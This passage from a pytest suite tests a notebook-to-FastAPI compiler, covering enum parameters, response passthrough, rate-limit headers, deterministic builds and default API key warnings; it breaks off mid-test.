    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def loose(a: any = 1, cb: callable = None, n: int = 2) -> int:\n"
                    "    return n\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.get("/openapi.json").status_code == 200
assert client.post("/loose", json={{}}, headers=headers).json() == {{"result": 2}}
resp = client.post("/loose", json={{"a": [1], "cb": "x", "n": 5}}, headers=headers)
assert resp.json() == {{"result": 5}}, resp.text
assert client.post("/loose", json={{"n": "z"}}, headers=headers).status_code == 422
print("BUILTIN_FUNC_ANNOTATION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "BUILTIN_FUNC_ANNOTATION_E2E_OK" in proc.stdout


def test_directives_above_a_decorated_function_still_apply(tmp_path):
    """Confirmed before this: a "# notebook-to-api: background" / "private"
    comment directly above `@functools.lru_cache` (a decorator line between
    the directive and the def) was silently ignored -- the function stayed
    synchronous, and a "private" one was exposed as a public endpoint."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import functools\n"
                    "# notebook-to-api: background\n"
                    "@functools.lru_cache(maxsize=None)\n"
                    "def slow(n: int = 3) -> int:\n    return n * 2\n\n"
                    "# notebook-to-api: private\n"
                    "@functools.lru_cache\n"
                    "def hidden(n: int = 1) -> int:\n    return n\n\n"
                    "# notebook-to-api: background\n"
                    "def plain_bg(n: int = 1) -> int:\n    return n\n\n"
                    "@functools.lru_cache\n"
                    "def sync_fn(n: int = 1) -> int:\n    return n + 1\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys, time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

for name in ("/slow", "/plain_bg"):
    body = client.post(name, json={{}}, headers=headers).json()
    assert "task_id" in body, (name, body)
task_id = client.post("/slow", json={{"n": 4}}, headers=headers).json()["task_id"]
for _ in range(50):
    task = client.get("/tasks/" + task_id, headers=headers).json()
    if task["status"] != "processing":
        break
    time.sleep(0.1)
assert task["status"] == "completed" and task["result"] == 8, task

assert client.post("/hidden", json={{}}, headers=headers).status_code == 404
assert client.post("/sync_fn", json={{}}, headers=headers).json() == {{"result": 2}}
print("DECORATED_DIRECTIVES_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "DECORATED_DIRECTIVES_E2E_OK" in proc.stdout


def test_circular_return_value_reports_a_clear_error_and_valid_returns_still_serialize(tmp_path):
    """Confirmed before this: a function returning a self-referencing dict
    answered 500 "...not JSON-serializable: maximum recursion depth
    exceeded" -- an interpreter message that never mentions the circular
    reference. Ordinary (including deeply nested but finite) results and
    other serialization failures keep their behavior."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def circular() -> dict:\n    d = {}\n    d['self'] = d\n    return d\n\n"
                    "def nested() -> dict:\n    return {'a': {'b': [1, {'c': float('nan')}]}}\n\n"
                    "def opaque():\n    return int\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

resp = client.post("/circular", json={{}}, headers=headers)
assert resp.status_code == 500, resp.text
detail = resp.json()["detail"]
assert "circular reference" in detail and "recursion" not in detail, detail

assert client.post("/nested", json={{}}, headers=headers).json() == {{
    "result": {{"a": {{"b": [1, {{"c": None}}]}}}}
}}

resp = client.post("/opaque", json={{}}, headers=headers)
assert resp.status_code == 500 and "not JSON-serializable" in resp.json()["detail"]
assert "circular" not in resp.json()["detail"]
print("CIRCULAR_RETURN_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "CIRCULAR_RETURN_E2E_OK" in proc.stdout


def test_instance_defaults_are_not_shared_between_requests(tmp_path):
    """Confirmed before this: `p: Plain = Plain()` was built once at import and
    Pydantic only copies *unhashable* defaults, so a function mutating its
    default saw (and leaked) state from every earlier request: item counts
    went 1, 2, 3. Mutable instances now get a per-request copy; scalar,
    date and enum call-defaults keep their value and their OpenAPI default."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import datetime as dt\n"
                    "class Plain:\n    def __init__(self):\n        self.items = []\n\n"
                    "def grow(p: Plain = Plain()) -> int:\n"
                    "    p.items.append(1)\n    return len(p.items)\n\n"
                    "def scalars(x: float = float('2.5'), d: dt.date = dt.date(2020, 1, 2)) -> str:\n"
                    "    return f'{x} {d}'\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

counts = [client.post("/grow", json={{}}, headers=headers).json()["result"] for _ in range(3)]
assert counts == [1, 1, 1], counts

assert client.post("/scalars", json={{}}, headers=headers).json() == {{"result": "2.5 2020-01-02"}}
props = client.get("/openapi.json").json()["components"]["schemas"]["ScalarsRequest"]["properties"]
assert props["x"]["default"] == 2.5 and props["d"]["default"] == "2020-01-02", props
print("INSTANCE_DEFAULT_ISOLATION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "INSTANCE_DEFAULT_ISOLATION_E2E_OK" in proc.stdout


def test_non_utf8_bytes_default_does_not_break_openapi_json(tmp_path):
    """Confirmed before this: `b: bytes = b'\\xff\\x00'` made /openapi.json
    raise UnicodeDecodeError (a 500), taking /docs and SDK generation down
    for the whole app. The function still receives the real bytes, and a
    valid-UTF-8 bytes default keeps its OpenAPI default."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def raw(b: bytes = b'\\xff\\x00', t: bytes = b'ab') -> list:\n"
                    "    return [list(b), list(t)]\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

resp = client.get("/openapi.json")
assert resp.status_code == 200, resp.text
props = resp.json()["components"]["schemas"]["RawRequest"]["properties"]
assert props["t"]["default"] == "ab", props
assert client.post("/raw", json={{}}, headers=headers).json() == {{"result": [[255, 0], [97, 98]]}}
print("BYTES_DEFAULT_OPENAPI_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "BYTES_DEFAULT_OPENAPI_E2E_OK" in proc.stdout


def test_endpoint_returning_a_response_object_is_served_as_is(tmp_path):
    """Confirmed before this: returning HTMLResponse/JSONResponse(status_code=201)
    produced {"result": {"status_code", "body", "raw_headers", ...}} and a
    StreamingResponse produced a 500, instead of the response the notebook built."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import io\n"
                    "from fastapi.responses import HTMLResponse, JSONResponse, StreamingResponse\n"
                    "def page(n: int):\n"
                    "    return HTMLResponse('<b>hi</b>')\n"
                    "def made(n: int):\n"
                    "    return JSONResponse({'a': n}, status_code=201)\n"
                    "def stream(n: int):\n"
                    "    return StreamingResponse(io.BytesIO(b'abc'), media_type='text/plain')\n"
                    "def plain(n: int):\n"
                    "    return {'a': n}\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

r = client.post("/page", json={{"n": 1}}, headers=headers)
assert r.status_code == 200 and r.text == "<b>hi</b>", r.text
assert r.headers["content-type"].startswith("text/html"), r.headers
r = client.post("/made", json={{"n": 1}}, headers=headers)
assert r.status_code == 201 and r.json() == {{"a": 1}}, r.text
r = client.post("/stream", json={{"n": 1}}, headers=headers)
assert r.status_code == 200 and r.text == "abc", r.text
assert client.post("/plain", json={{"n": 2}}, headers=headers).json() == {{"result": {{"a": 2}}}}
print("RESPONSE_PASSTHROUGH_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "RESPONSE_PASSTHROUGH_E2E_OK" in proc.stdout


def test_non_finite_float_literal_default_does_not_break_app_import(tmp_path):
    """Confirmed before this: `x: float = 1e400` (inf, also nested in a list)
    was emitted as a bare `inf`, a NameError that kept the whole generated app
    from importing. The function must still receive the real infinity."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def big(x: float = 1e400, y: float = -1e400, z: list = [1e400, 2]) -> list:\n"
                    "    return [x > 1e308, y < -1e308, z[0] > 1e308, z[1]]\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.get("/openapi.json").status_code == 200
resp = client.post("/big", json={{}}, headers=headers)
assert resp.json() == {{"result": [True, True, True, 2]}}, resp.text
print("INF_DEFAULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "INF_DEFAULT_E2E_OK" in proc.stdout


def test_returned_response_object_keeps_rate_limit_headers(tmp_path):
    """Confirmed before this: an endpoint returning its own Response lost the
    X-RateLimit-* headers every other 200 carries, because FastAPI drops the
    dependencies' headers when the endpoint returns a Response itself."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "from fastapi.responses import HTMLResponse\n"
                    "def page(n: int):\n"
                    "    return HTMLResponse('<b>hi</b>')\n"
                    "# notebook-to-api: rate-limit 5\n"
                    "def limited(n: int):\n"
                    "    return HTMLResponse('lim')\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import os, sys

os.environ["NOTEBOOK_API_RATE_LIMIT_PER_MINUTE"] = "50"
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

for path in ("/page", "/limited"):
    resp = client.post(path, json={{"n": 1}}, headers=headers)
    assert resp.status_code == 200 and resp.headers["content-type"].startswith("text/html"), resp.text
    assert "x-ratelimit-limit" in resp.headers, (path, dict(resp.headers))
print("RESPONSE_RATE_LIMIT_HEADERS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "RESPONSE_RATE_LIMIT_HEADERS_E2E_OK" in proc.stdout


def test_relative_imports_are_not_written_to_requirements(tmp_path):
    """Confirmed before this: `from .pkg import x` / `from ..a import b`
    put `pkg` / `a` in requirements.txt, so pip installed (or failed on) an
    unrelated PyPI project named after a sibling file."""
    notebook_path = tmp_path / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "from .pkg import x\n"
                    "from ..a import b\n"
                    "from . import sibling\n"
                    "import yaml\n"
                    "def f(n: int):\n"
                    "    return n\n"
                ),
            }],
        }),
        encoding="utf-8",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook_path), str(out))
    lines = (out / "requirements.txt").read_text().split()
    names = {line.split("==")[0].lower() for line in lines}
    assert "pyyaml" in names
    assert not names & {"pkg", "a", "sibling"}, lines


def test_notebook_atexit_handlers_run_when_the_server_gets_sigterm(tmp_path):
    """Confirmed before this: uvicorn re-raises SIGTERM (what `docker stop` and
    Kubernetes send) after its graceful shutdown, which skips atexit, so a
    notebook's own cleanup (closing connections, removing temp files) never ran.
    Handlers must run exactly once, on SIGTERM and on a plain interpreter exit."""
    import signal

    workdir = tmp_path / "workdir"
    workdir.mkdir()
    marker = tmp_path / "marker.txt"
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import atexit, os\n"
                    "def _cleanup():\n"
                    "    with open(os.environ['N2A_MARKER'], 'a') as f:\n"
                    "        f.write('x')\n"
                    "atexit.register(_cleanup)\n"
                    "def ping(n: int):\n"
                    "    return n\n"
                ),
            }],
        }),
        encoding="utf-8",
    )
    compile_notebook(str(notebook_path), str(workdir / "generated"))
    port = _free_tcp_port()
    env = dict(os.environ, N2A_MARKER=str(marker))
    env["PYTHONPATH"] = f"{PROJECT_ROOT}{os.pathsep}{workdir}{os.pathsep}{env.get('PYTHONPATH', '')}"
    server = subprocess.Popen(
        [sys.executable, "-m", "uvicorn", "generated.app:app", "--host", "127.0.0.1", "--port", str(port)],
        cwd=str(workdir), env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    try:
        _wait_until_serving(f"http://127.0.0.1:{port}", time.time() + 20)
        server.send_signal(signal.SIGTERM)
        server.wait(timeout=15)
    finally:
        if server.poll() is None:
            server.kill()

    assert marker.read_text() == "x"


def test_openapi_documents_the_413_every_post_endpoint_can_return(tmp_path):
    """Confirmed before this: POST /plain (and background POST /bg) answered 413
    for a body over NOTEBOOK_API_MAX_REQUEST_BYTES while their OpenAPI
    responses listed only 200/401/422/429/500, so generated clients had no
    413 in the contract. The documented status must match the real one."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def plain(n: int = 1) -> int:\n"
                    "    return n\n"
                    "# notebook-to-api: background\n"
                    "def bg(n: int = 1) -> int:\n"
                    "    return n\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import json, os, sys

os.environ["NOTEBOOK_API_MAX_REQUEST_BYTES"] = "1000"
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key", "Content-Type": "application/json"}}
paths = client.get("/openapi.json").json()["paths"]

for name in ("plain", "bg"):
    actual = client.post("/" + name, content=json.dumps({{"n": 1, "pad": "x" * 2000}}), headers=headers)
    assert actual.status_code == 413, (name, actual.status_code)
    assert "413" in paths["/" + name]["post"]["responses"], (name, sorted(paths["/" + name]["post"]["responses"]))
print("OPENAPI_413_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OPENAPI_413_E2E_OK" in proc.stdout


def test_compile_output_is_identical_across_hash_seeds(tmp_path):
    """Acceptance: compiling the same notebook in processes with different
    PYTHONHASHSEED values (which reorders set/dict-of-set iteration) writes
    byte-identical files, apart from .compile_metadata.json (timestamp and
    absolute source path). A set-ordered requirements.txt, env example or
    route list would otherwise churn on every build."""
    source = (
        "import os, sys, json, re, math, numpy, pandas, requests, yaml, PIL, sklearn, cv2, scipy, bs4\n"
        "from typing import Optional, List, Dict, Set, Tuple\n"
        "import enum\n"
        "class C(enum.Enum):\n"
        "    A = 'a'\n"
        "    B = 'b'\n"
        "# notebook-to-api: tag math\n"
        "def f1(a: int, b: Set[int] = {3, 1, 2}, c: C = C.A, d: Dict[str, int] = {'z': 1, 'a': 2}):\n"
        "    return a\n"
        "# notebook-to-api: background\n"
        "def f3(n: int):\n"
        "    return n\n"
        "# notebook-to-api: cache 5\n"
        "def f4(n: int):\n"
        "    return n\n"
        "def f5(tags: Optional[List[str]] = None, s: Tuple[int, ...] = (1, 2)):\n"
        "    return 1\n"
        "os.environ.get('ZED'); os.environ.get('ALPHA'); os.getenv('MID_KEY')\n"
    )

    trees = []
    for seed in ("1", "2", "3"):
        workdir = tmp_path / f"seed{seed}"
        workdir.mkdir()
        (workdir / "nb.ipynb").write_text(
            json.dumps({
                "nbformat": 4, "nbformat_minor": 5, "metadata": {},
                "cells": [{
                    "cell_type": "code", "execution_count": None, "metadata": {},
                    "outputs": [], "source": source,
                }],
            }),
            encoding="utf-8",
        )
        proc = subprocess.run(
            [sys.executable, "-c",
             f"import sys; sys.path.insert(0, {str(PROJECT_ROOT)!r}); "
             "from backend.compiler import compile_notebook; "
             "compile_notebook('nb.ipynb', 'out')"],
            cwd=str(workdir), capture_output=True, text=True, timeout=60,
            env=dict(os.environ, PYTHONHASHSEED=seed),
        )
        assert proc.returncode == 0, proc.stdout + proc.stderr
        out = workdir / "out"
        trees.append({
            str(path.relative_to(out)): path.read_bytes()
            for path in sorted(out.rglob("*"))
            if path.is_file() and path.name != ".compile_metadata.json"
            and "__pycache__" not in path.parts
        })

    assert "app.py" in trees[0] and "requirements.txt" in trees[0]
    for other in trees[1:]:
        assert other.keys() == trees[0].keys()
        differing = [name for name in trees[0] if trees[0][name] != other[name]]
        assert not differing, differing


@pytest.mark.skipif(sys.version_info < (3, 12), reason="PEP 695 syntax needs Python 3.12+")
def test_pep695_generic_function_type_parameters_do_not_break_app_import(tmp_path):
    """Confirmed before this: `def echo[T](x: T) -> T` (valid Python 3.12) left
    the bare `T` in the generated request model, which raised AttributeError
    (`notebook_module` has no attribute `T`) and kept the whole app from
    importing. A type parameter now behaves like `Any`."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def echo[T](x: T, n: int = 2) -> T:\n"
                    "    return x\n"
                    "def first[T: (int, str)](items: list[T], default: T | None = None) -> T | None:\n"
                    "    return items[0] if items else default\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.get("/openapi.json").status_code == 200
assert client.post("/echo", json={{"x": "hi"}}, headers=headers).json() == {{"result": "hi"}}
assert client.post("/first", json={{"items": [7, 8]}}, headers=headers).json() == {{"result": 7}}
print("PEP695_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "PEP695_E2E_OK" in proc.stdout


@pytest.mark.skipif(sys.version_info < (3, 11), reason="except* needs Python 3.11+")
def test_cell_that_parses_but_does_not_compile_is_dropped_not_shipped(tmp_path):
    """Confirmed before this: `return` inside an `except*` block passes
    ast.parse but not compile(), so it was copied into the runtime module and
    the generated app crashed on import with SyntaxError -- taking the valid
    cells' endpoints down too. It is now dropped (and reported) like any other
    invalid cell, while a top-level `await` cell is still kept."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    sources = [
        "def ok(n: int):\n    return n\n",
        "def bad(n: int):\n    try:\n        r = 1\n    except* ValueError:\n        return 0\n    return r\n",
        "import asyncio\nawait asyncio.sleep(0)\ndef ok2(n: int):\n    return n\n",
    ]
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [
                {"cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [], "source": src}
                for src in sources
            ],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
assert client.post("/ok", json={{"n": 1}}, headers=headers).json() == {{"result": 1}}
assert client.post("/ok2", json={{"n": 2}}, headers=headers).json() == {{"result": 2}}
assert client.post("/bad", json={{"n": 1}}, headers=headers).status_code == 404
print("COMPILE_ERROR_CELL_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "COMPILE_ERROR_CELL_E2E_OK" in proc.stdout


def test_compiled_app_serves_intenum_and_strenum_parameters_with_enum_defaults(tmp_path):
    """IntEnum / StrEnum parameters: the notebook receives real enum members
    (so `level + 1` and isinstance work), omitted ones use the enum default,
    values outside the enum are 422s, the OpenAPI schema carries the default,
    and an enum return value serializes as its value."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import enum\n"
                    "class Level(enum.IntEnum):\n    LOW = 1\n    HIGH = 5\n"
                    "class Mode(enum.StrEnum):\n    FAST = 'fast'\n    SLOW = 'slow'\n"
                    "def rate(level: Level = Level.HIGH, mode: Mode = Mode.FAST) -> dict:\n"
                    "    return {'level': level, 'is_level': isinstance(level, Level),\n"
                    "            'mode': mode, 'is_mode': isinstance(mode, Mode), 'next': level + 1}\n"
                    "def back() -> Level:\n    return Level.LOW\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(path, body):
    return client.post(path, json=body, headers=headers)

default = post("/rate", {{}}).json()["result"]
assert default == {{"level": 5, "is_level": True, "mode": "fast", "is_mode": True, "next": 6}}, default
explicit = post("/rate", {{"level": 1, "mode": "slow"}}).json()["result"]
assert explicit == {{"level": 1, "is_level": True, "mode": "slow", "is_mode": True, "next": 2}}, explicit
assert post("/rate", {{"level": 3}}).status_code == 422
assert post("/rate", {{"mode": "x"}}).status_code == 422
assert post("/back", {{}}).json() == {{"result": 1}}

props = client.get("/openapi.json").json()["components"]["schemas"]["RateRequest"]["properties"]
assert props["level"]["default"] == 5 and props["mode"]["default"] == "fast", props
print("ENUM_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ENUM_E2E_OK" in proc.stdout


def test_forward_reference_conversion_applies_to_annotations_not_default_expressions():
    from backend.generator.api_generator import _resolve_annotation_source

    # In a default value, a string argument is just a string.
    assert _resolve_annotation_source("float('inf')", forward_refs=False)[0] == "float('inf')"
    assert _resolve_annotation_source("os.environ.get('HOME', 'x')", forward_refs=False)[0] == (
        "notebook_module.os.environ.get('HOME', 'x')"
    )


def _notebook_with_error_cells():
    import nbformat

    notebook = nbformat.v4.new_notebook()
    ok = nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    ok.outputs = [nbformat.v4.new_output("stream", name="stdout", text="fine\n")]
    markdown = nbformat.v4.new_markdown_cell("not code")
    broken = nbformat.v4.new_code_cell("x = 1\nscratch_value\n")
    broken.outputs = [nbformat.v4.new_output(
        "error", ename="NameError", evalue="name 'scratch_value' is not defined",
        traceback=["\x1b[0;31m---> 2\x1b[0m scratch_value\n", "NameError: ..."],
    )]
    no_line = nbformat.v4.new_code_cell("1 / 0")
    no_line.outputs = [nbformat.v4.new_output(
        "error", ename="ZeroDivisionError", evalue="division by zero", traceback=[],
    )]
    notebook.cells = [ok, markdown, broken, no_line]
    return notebook


def test_find_cells_with_error_outputs_reports_cells_that_failed_when_last_run():
    from backend.compiler import _find_cells_with_error_outputs

    found = _find_cells_with_error_outputs(_notebook_with_error_cells())

    # Numbered among *code* cells only (the markdown cell doesn't count).
    assert found == [
        {"cell": 2, "line": 2, "error": "NameError", "message": "name 'scratch_value' is not defined"},
        {"cell": 3, "line": None, "error": "ZeroDivisionError", "message": "division by zero"},
    ]


def test_find_cells_with_error_outputs_is_empty_for_a_clean_notebook():
    import nbformat

    from backend.compiler import _find_cells_with_error_outputs

    clean = nbformat.v4.new_notebook()
    clean.cells = [nbformat.v4.new_code_cell("x = 1\n"), nbformat.v4.new_markdown_cell("hi")]
    assert _find_cells_with_error_outputs(clean) == []


def test_compiled_app_flags_and_can_refuse_the_default_api_key(tmp_path):
    """Confirmed before this: an app deployed with NOTEBOOK_API_KEY unset
    silently accepted the built-in default key -- published in this project's
    own source -- with no warning and no way to tell from the outside."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": "def add(a: int, b: int) -> int:\n    return a + b\n",
            }],
        }),
        encoding="utf-8",
    )

    compile_script = (
